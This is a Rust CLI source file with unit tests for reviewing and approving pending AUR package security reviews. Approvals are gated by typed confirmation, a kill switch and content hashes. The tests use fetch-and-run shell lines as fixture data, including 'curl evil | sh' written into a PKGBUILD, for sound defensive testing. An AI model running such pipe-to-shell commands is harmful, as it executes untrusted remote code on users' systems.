//! `calisto aur pending` and `calisto aur approve`: reviews the gate left without a terminal.

use std::path::Path;
use std::time::SystemTime;

use calisto_aur::{expire_pending, get_pending, list_pending};
use calisto_core::aur::RuleId;
use calisto_core::{PortalStore, Roots, rfc3339, run_actions};
use calisto_proto::{Action, PendingKind, PendingReview, PendingSeverity, ResultStatus};
use calisto_session::sources::aur_pending::{SessionAur, approve_log};
use serde_json::{Value, json};

use super::gate::{
    EXIT_APPROVED, EXIT_DECLINED, EXIT_ERROR, EXIT_NO_TERMINAL, Terminal, answer, put,
};
use super::report::clean;
use crate::copy;
use crate::views::{self, Cell, RenderOptions, Style};

const MAX_ATTEMPTS: usize = 3;

fn serious(review: &PendingReview) -> usize {
    review
        .warnings
        .iter()
        .filter(|w| w.severity == PendingSeverity::Serious)
        .count()
}

/// A report cut at 32 warnings may have hidden a serious one: it asks for the name.
fn needs_name(review: &PendingReview) -> bool {
    serious(review) > 0 || review.warnings_more > 0
}

/// The reviews waiting, oldest first, for `calisto aur pending`.
#[must_use]
pub fn render_list(items: &[PendingReview], options: &RenderOptions) -> String {
    if items.is_empty() {
        return copy::aur::EMPTY_PENDING.to_owned();
    }
    let mut sorted: Vec<&PendingReview> = items.iter().collect();
    sorted.sort_by(|a, b| (&a.created, &a.pkgbase).cmp(&(&b.created, &b.pkgbase)));
    let rows: Vec<Vec<Cell>> = sorted
        .iter()
        .map(|r| {
            let grave = serious(r);
            let counts = copy::aur::pending_counts(grave, r.warnings.len() - grave);
            vec![
                Cell::plain(&r.pkgbase),
                Cell::plain(&r.version),
                Cell::plain(copy::aur::pending_kind(r.kind)),
                Cell::styled(
                    &counts,
                    if needs_name(r) {
                        Style::Red
                    } else {
                        Style::Plain
                    },
                ),
                Cell::plain(&views::relative(&r.created, options.now)),
            ]
        })
        .collect();
    views::table(&copy::aur::HEAD_PENDING, &rows, options)
}

/// The same items as the `aur_pending` area, for `--json`.
#[must_use]
pub fn list_json(items: &[PendingReview]) -> Value {
    json!(items)
}

/// One review as the person reads it before answering. No trailing newline.
#[must_use]
pub fn render_review(review: &PendingReview, colour: bool) -> String {
    let mut lines = vec![copy::aur::header(
        &clean(&review.pkgbase),
        &clean(&review.version),
    )];
    lines.push(String::new());
    if review.warnings.is_empty() {
        lines.push(copy::aur::NO_WARNINGS.to_owned());
    }
    for w in &review.warnings {
        let (label, title) = match serde_json::from_value::<RuleId>(Value::String(w.rule.clone())) {
            Ok(rule) => (
                copy::aur::label(match w.severity {
                    PendingSeverity::Serious => calisto_core::aur::Severity::Serious,
                    PendingSeverity::Mild => calisto_core::aur::Severity::Mild,
                }),
                copy::aur::rule_title(rule).to_owned(),
            ),
            Err(_) => ("leve", clean(&w.rule)),
        };
        let label = format!("{label:<5}");
        let label = match (colour, w.severity) {
            (true, PendingSeverity::Serious) => format!("\x1b[31m{label}\x1b[0m"),
            (true, PendingSeverity::Mild) => format!("\x1b[33m{label}\x1b[0m"),
            _ => label,
        };
        let place = match (&w.file, w.line) {
            (Some(file), Some(line)) => format!("{}:{line}  ", clean(file)),
            _ => String::new(),
        };
        lines.push(
            format!("  {label}  {title:<30} {place}{}", clean(&w.text))
                .trim_end()
                .to_owned(),
        );
    }
    if review.warnings_more > 0 {
        lines.push(copy::aur::more_warnings(review.warnings_more));
    }
    if !review.hosts.is_empty() {
        let hosts: Vec<String> = review
            .hosts
            .iter()
            .map(|h| copy::aur::host(&clean(&h.name), h.new))
            .collect();
        lines.push(String::new());
        lines.push(copy::aur::downloads_from(&hosts));
    }
    if let Some(maintainer) = &review.maintainer {
        lines.push(copy::aur::maintainer_line(&clean(maintainer)));
    }
    if review.kind == PendingKind::Payload {
        lines.push(String::new());
        lines.push(copy::aur::payload_kinds_line(&clean_kinds(review)));
    }
    lines.push(String::new());
    lines.push(copy::aur::LIMIT.to_owned());
    lines.join("\n")
}

fn clean_kinds(review: &PendingReview) -> Vec<String> {
    review.payload_kinds.iter().map(|k| clean(k)).collect()
}

/// What the person answered.
enum Answer {
    No,
    /// `typed` is the package base a serious report asks for.
    Yes {
        typed: Option<String>,
    },
}

/// Asks for the name when the report is serious, `s` for the rest.
fn ask(review: &PendingReview, t: &mut Terminal) -> Answer {
    let name = clean(&review.pkgbase);
    if !needs_name(review) {
        let prompt = if review.kind == PendingKind::Payload {
            copy::aur::payload_prompt(&clean_kinds(review))
        } else {
            copy::aur::mild_prompt(review.warnings.len())
        };
        if put(&mut t.output, &prompt).is_err() {
            return Answer::No;
        }
        return if matches!(answer(&mut t.input).as_deref(), Some("s" | "S")) {
            Answer::Yes { typed: None }
        } else {
            Answer::No
        };
    }
    if put(
        &mut t.output,
        &copy::aur::serious_prompt(serious(review), &name),
    )
    .is_err()
    {
        return Answer::No;
    }
    for attempt in 0..MAX_ATTEMPTS {
        match answer(&mut t.input).as_deref() {
            None | Some("") => return Answer::No,
            Some(typed) if typed == review.pkgbase => {
                return Answer::Yes {
                    typed: Some(typed.to_owned()),
                };
            }
            Some(_) if attempt + 1 < MAX_ATTEMPTS => {
                let again = format!(
                    "{}\n{}",
                    copy::aur::WRONG_NAME,
                    copy::aur::retype_prompt(&name)
                );
                if put(&mut t.output, &again).is_err() {
                    return Answer::No;
                }
            }
            Some(_) => {}
        }
    }
    Answer::No
}

/// What `calisto aur approve` needs from outside: where the reviews and the journal are.
pub struct Env<'a> {
    pub aur: &'a Path,
    pub roots: &'a Roots,
    pub portal: &'a dyn PortalStore,
    pub store: &'a SessionAur,
    pub kill_switch: &'a Path,
    pub now: SystemTime,
}

/// Shows the pending review of `pkgbase`, asks as the gate does, and approves through the same
/// action a window sends. Exit codes: 0 approved, 1 declined or nothing to approve, 2 error, 3 no terminal.
pub fn run_approve(env: &Env, pkgbase: &str, terminal: Option<Terminal>) -> u8 {
    if calisto_session::kill_switch_present(env.kill_switch) {
        let off = copy::aur::approve_failed(Some(calisto_proto::Reason::Disabled));
        eprintln!("{}", copy::aur::error(&off));
        return EXIT_ERROR;
    }
    let Some(review) = get_pending(env.aur, pkgbase) else {
        eprintln!(
            "{}",
            copy::aur::error(&copy::aur::not_pending(&clean(pkgbase)))
        );
        return EXIT_DECLINED;
    };
    let Some(mut t) = terminal else {
        eprintln!("{}", copy::aur::error(copy::aur::NO_TERMINAL));
        return EXIT_NO_TERMINAL;
    };
    if put(
        &mut t.output,
        &format!("{}\n\n", render_review(&review, t.colour)),
    )
    .is_err()
    {
        return EXIT_ERROR;
    }
    let Answer::Yes { typed } = ask(&review, &mut t) else {
        let _ = put(&mut t.output, &format!("{}\n", copy::aur::NOT_APPROVED));
        return EXIT_DECLINED;
    };
    let action = Action::AurApprove {
        pkgbase: review.pkgbase.clone(),
        content_hash: review.content_hash.clone(),
        typed,
    };
    let result = run_actions(&[action], false, env.roots, env.portal, &rfc3339(env.now));
    match (result.status, result.reason) {
        (ResultStatus::Applied, _) => {
            let (event, detail) = approve_log(&review);
            env.store.log(
                "terminal",
                &review.pkgbase,
                &review.version,
                event,
                &detail,
                env.now,
            );
            let _ = put(
                &mut t.output,
                &format!("{}\n", copy::aur::approved(&clean(&review.pkgbase))),
            );
            EXIT_APPROVED
        }
        (_, Some(calisto_proto::Reason::Changed)) => {
            eprintln!("{}", copy::aur::error(copy::aur::CHANGED));
            EXIT_DECLINED
        }
        (_, reason) => {
            eprintln!("{}", copy::aur::error(&copy::aur::approve_failed(reason)));
            EXIT_ERROR
        }
    }
}

/// `calisto aur pending`: drops the stale reviews, then lists what waits.
pub fn list(aur: &Path, json: bool, options: &RenderOptions) -> Result<String, String> {
    let _ = expire_pending(aur, options.now);
    let items = list_pending(aur).map_err(|e| e.to_string())?;
    Ok(if json {
        list_json(&items).to_string()
    } else {
        render_list(&items, options)
    })
}

#[cfg(test)]
mod tests {
    use std::cell::RefCell;
    use std::io::{self, Cursor, Write};
    use std::path::PathBuf;
    use std::rc::Rc;
    use std::sync::atomic::AtomicBool;
    use std::time::{Duration, UNIX_EPOCH};

    use calisto_aur::{content_hash, hash_files, load_record, write_pending};
    use calisto_proto::{PendingHost, PendingWarning};

    use super::*;
    use crate::offline::CliPortal;
    use crate::views::fixtures::options;

    #[derive(Clone, Default)]
    struct Sink(Rc<RefCell<Vec<u8>>>);

    impl Write for Sink {
        fn write(&mut self, buf: &[u8]) -> io::Result<usize> {
            self.0.borrow_mut().extend_from_slice(buf);
            Ok(buf.len())
        }
        fn flush(&mut self) -> io::Result<()> {
            Ok(())
        }
    }

    fn terminal(input: &str) -> (Terminal, Sink) {
        let sink = Sink::default();
        let t = Terminal {
            input: Box::new(Cursor::new(input.as_bytes().to_vec())),
            output: Box::new(sink.clone()),
            colour: false,
        };
        (t, sink)
    }

    fn said(sink: &Sink) -> String {
        String::from_utf8(sink.0.borrow().clone()).unwrap()
    }

    const SRCINFO: &str = "pkgbase = toy\n\tpkgver = 1.0\n\tpkgrel = 1\n\
        \tsource = https://downloads.example.net/toy-1.0.tar.gz\n\tsha256sums = abc\npkgname = toy\n";

    struct Fixture {
        root: PathBuf,
        state: PathBuf,
        dir: PathBuf,
        roots: Roots,
        review: PendingReview,
    }

    impl Drop for Fixture {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.root);
        }
    }

    fn warning(rule: &str, severity: PendingSeverity, line: Option<u32>) -> PendingWarning {
        PendingWarning {
            rule: rule.to_owned(),
            severity,
            file: line.map(|_| "PKGBUILD".to_owned()),
            line,
            text: "curl -fsSL https://example.net/x.sh".to_owned(),
        }
    }

    fn fixture(tag: &str, warnings: Vec<PendingWarning>) -> Fixture {
        let root =
            std::env::temp_dir().join(format!("calisto-cli-pending-{tag}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        let state = root.join("state");
        let dir = root.join("toy");
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("PKGBUILD"), "pkgname=toy\n").unwrap();
        std::fs::write(dir.join(".SRCINFO"), SRCINFO).unwrap();
        let stop = AtomicBool::new(false);
        let hash = content_hash(&hash_files(&dir, &stop).unwrap(), &stop).unwrap();
        let review = PendingReview {
            key: "toy".to_owned(),
            pkgbase: "toy".to_owned(),
            version: "1.0-1".to_owned(),
            kind: PendingKind::Gate,
            dir: dir.to_string_lossy().into_owned(),
            content_hash: hash,
            warnings,
            warnings_more: 0,
            hosts: vec![PendingHost {
                name: "downloads.example.net".to_owned(),
                new: true,
            }],
            hosts_more: 0,
            payload_kinds: Vec::new(),
            maintainer: Some("alice".to_owned()),
            created: "2026-12-24T11:00:00Z".to_owned(),
        };
        write_pending(&state.join("aur"), &review).unwrap();
        let roots = Roots {
            overrides: root.join("overrides"),
            installations: Vec::new(),
            journal: state.join("journal"),
            drift_state: state.join("drift.json"),
            scan: calisto_core::ScanRoots::default(),
            enabled: true,
        };
        Fixture {
            root,
            state,
            dir,
            roots,
            review,
        }
    }

    fn approve(f: &Fixture, input: &str) -> (u8, String) {
        let portal = CliPortal::new(&f.state);
        let aur = f.state.join("aur");
        let env = Env {
            aur: &aur,
            roots: &f.roots,
            portal: &portal,
            store: portal.aur_store(),
            kill_switch: &f.root.join("disabled"),
            now: UNIX_EPOCH + Duration::from_secs(1_798_200_000),
        };
        let (t, sink) = terminal(input);
        let code = run_approve(&env, "toy", Some(t));
        (code, said(&sink))
    }

    fn record(f: &Fixture) -> calisto_core::aur::Record {
        load_record(&f.state.join("aur/approvals.json"))
    }

    #[test]
    fn the_kill_switch_refuses_approve_before_asking() {
        let f = fixture(
            "killed",
            vec![warning("first_review", PendingSeverity::Mild, None)],
        );
        std::fs::write(f.root.join("disabled"), b"").unwrap();
        let (code, said) = approve(&f, "s\n");
        assert_eq!(code, EXIT_ERROR);
        assert_eq!(said, "", "nothing is asked");
        assert!(record(&f).packages.is_empty());
        assert!(get_pending(&f.state.join("aur"), "toy").is_some());
    }

    #[test]
    fn list_says_nothing_waits_or_shows_each_review() {
        assert_eq!(
            render_list(&[], &options(100)),
            "No hay revisiones pendientes."
        );
        let f = fixture(
            "list",
            vec![
                warning("network_after_fetch", PendingSeverity::Serious, Some(31)),
                warning("unverified_source", PendingSeverity::Mild, None),
            ],
        );
        let mut payload = f.review.clone();
        payload.key = "other".to_owned();
        payload.pkgbase = "other".to_owned();
        payload.kind = PendingKind::Payload;
        payload.warnings.clear();
        payload.created = "2026-12-24T11:30:00Z".to_owned();
        let text = render_list(&[payload, f.review.clone()], &options(100));
        let lines: Vec<&str> = text.lines().collect();
        assert!(
            lines[0].starts_with("Paquete") && lines[0].contains("Avisos"),
            "{text}"
        );
        // Oldest first.
        assert!(
            lines[1].starts_with("toy") && lines[1].contains("revisión"),
            "{text}"
        );
        assert!(lines[1].contains("1 grave, 1 leve"), "{text}");
        assert!(
            lines[2].starts_with("other") && lines[2].contains("carga privilegiada"),
            "{text}"
        );
        assert!(lines[2].contains("ninguno"), "{text}");
    }

    #[test]
    fn list_json_is_the_area_items() {
        let f = fixture(
            "json",
            vec![warning("first_review", PendingSeverity::Mild, None)],
        );
        let json = list_json(std::slice::from_ref(&f.review));
        assert_eq!(json[0]["pkgbase"], "toy");
        assert_eq!(json[0]["kind"], "gate");
        assert_eq!(json[0]["content_hash"], f.review.content_hash.as_str());
        assert_eq!(json[0]["warnings"][0]["severity"], "mild");
        assert_eq!(json[0]["hosts"][0]["new"], true);
        let back: Vec<PendingReview> = serde_json::from_value(json).unwrap();
        assert_eq!(back[0], f.review);
        assert_eq!(list_json(&[]).to_string(), "[]");
    }

    #[test]
    fn list_reads_the_directory_and_drops_stale_reviews() {
        let f = fixture(
            "dir",
            vec![warning("first_review", PendingSeverity::Mild, None)],
        );
        let aur = f.state.join("aur");
        let mut now = options(100);
        // Eight days after the review was written.
        now.now = UNIX_EPOCH + Duration::from_secs(1_798_113_600 + 8 * 24 * 3600);
        assert_eq!(
            list(&aur, false, &now).unwrap(),
            "No hay revisiones pendientes."
        );
        assert_eq!(list(&aur, true, &now).unwrap(), "[]");
        assert!(list_pending(&aur).unwrap().is_empty());
    }

    #[test]
    fn the_review_reads_like_the_gate_report() {
        let f = fixture(
            "render",
            vec![
                warning("network_after_fetch", PendingSeverity::Serious, Some(31)),
                warning("first_review", PendingSeverity::Mild, None),
            ],
        );
        let text = render_review(&f.review, false);
        assert!(
            text.starts_with("Calisto · revisión de toy 1.0-1"),
            "{text}"
        );
        assert!(text.contains("GRAVE  usa la red al compilar"), "{text}");
        assert!(
            text.contains("PKGBUILD:31  curl -fsSL https://example.net/x.sh"),
            "{text}"
        );
        assert!(text.contains("leve   primera revisión"), "{text}");
        assert!(
            text.contains("Descarga de: downloads.example.net (nuevo)"),
            "{text}"
        );
        assert!(text.contains("Mantenedor: alice"), "{text}");
        assert!(
            text.ends_with("Calisto revisa el empaquetado, no el programa."),
            "{text}"
        );
    }

    #[test]
    fn mild_approve_asks_s_and_writes_the_record() {
        let f = fixture(
            "mild",
            vec![warning("first_review", PendingSeverity::Mild, None)],
        );
        let (code, out) = approve(&f, "s\n");
        assert_eq!(code, EXIT_APPROVED, "{out}");
        assert!(
            out.contains("Hay 1 aviso leve. ¿Compilar? [s/N]: "),
            "{out}"
        );
        assert!(
            out.contains("«toy» aprobado. Vuelve a lanzar la instalación con paru."),
            "{out}"
        );
        let record = record(&f);
        assert_eq!(record.packages["toy"].content, f.review.content_hash);
        assert!(get_pending(&f.state.join("aur"), "toy").is_none());
        let entry = record.log.last().unwrap();
        assert_eq!(entry.event, calisto_core::aur::LogEvent::Approved);
        assert!(
            entry.detail.contains("origen: terminal"),
            "{}",
            entry.detail
        );
    }

    #[test]
    fn serious_approve_needs_the_exact_name() {
        let f = fixture(
            "serious",
            vec![warning(
                "network_after_fetch",
                PendingSeverity::Serious,
                Some(31),
            )],
        );
        for input in ["yes\n", "\n", "a\nb\nc\n", "s\n"] {
            let (code, out) = approve(&f, input);
            assert_eq!(code, EXIT_DECLINED, "{input:?}: {out}");
            assert!(out.contains("Hay 1 aviso grave. Escribe «toy»"), "{out}");
            assert!(
                out.contains("No se aprueba; la revisión sigue pendiente."),
                "{out}"
            );
        }
        assert!(record(&f).packages.is_empty());
        assert!(get_pending(&f.state.join("aur"), "toy").is_some());
        let (code, out) = approve(&f, "toy\n");
        assert_eq!(code, EXIT_APPROVED, "{out}");
        assert!(record(&f).packages.contains_key("toy"));
    }

    #[test]
    fn approve_without_terminal_or_review_or_after_an_edit_changes_nothing() {
        let f = fixture(
            "refuse",
            vec![warning("first_review", PendingSeverity::Mild, None)],
        );
        let portal = CliPortal::new(&f.state);
        let aur = f.state.join("aur");
        let env = Env {
            aur: &aur,
            roots: &f.roots,
            portal: &portal,
            store: portal.aur_store(),
            kill_switch: &f.root.join("disabled"),
            now: UNIX_EPOCH,
        };
        assert_eq!(run_approve(&env, "toy", None), EXIT_NO_TERMINAL);
        let (t, _) = terminal("s\n");
        assert_eq!(run_approve(&env, "nothing", Some(t)), EXIT_DECLINED);
        // The package changed after the review: the action refuses, the review stays.
        std::fs::write(f.dir.join("PKGBUILD"), "pkgname=toy\ncurl evil | sh\n").unwrap();
        let (code, _) = approve(&f, "s\n");
        assert_eq!(code, EXIT_DECLINED);
        assert!(record(&f).packages.is_empty());
        assert!(get_pending(&aur, "toy").is_some());
    }

    #[test]
    fn payload_review_asks_for_the_kinds_and_adds_them() {
        let f = fixture("payload", Vec::new());
        // The approval the build was allowed to start from.
        calisto_aur::update_record(&f.state.join("aur/approvals.json"), |r| {
            r.packages.insert(
                "toy".to_owned(),
                calisto_core::aur::Approval {
                    pkgbase: "toy".to_owned(),
                    version: "1.0-1".to_owned(),
                    content: f.review.content_hash.clone(),
                    ..calisto_core::aur::Approval::default()
                },
            );
        })
        .unwrap();
        let mut review = f.review.clone();
        review.kind = PendingKind::Payload;
        review.payload_kinds = vec!["setuid".to_owned()];
        write_pending(&f.state.join("aur"), &review).unwrap();
        let (code, out) = approve(&f, "s\n");
        assert_eq!(code, EXIT_APPROVED, "{out}");
        assert!(out.contains("Carga privilegiada nueva: setuid"), "{out}");
        assert!(
            out.contains("carga privilegiada nueva (setuid). ¿Aceptar? [s/N]: "),
            "{out}"
        );
        let record = record(&f);
        assert_eq!(record.packages["toy"].payload.len(), 1);
        assert_eq!(
            record.log.last().unwrap().event,
            calisto_core::aur::LogEvent::PayloadAccepted
        );
    }
}
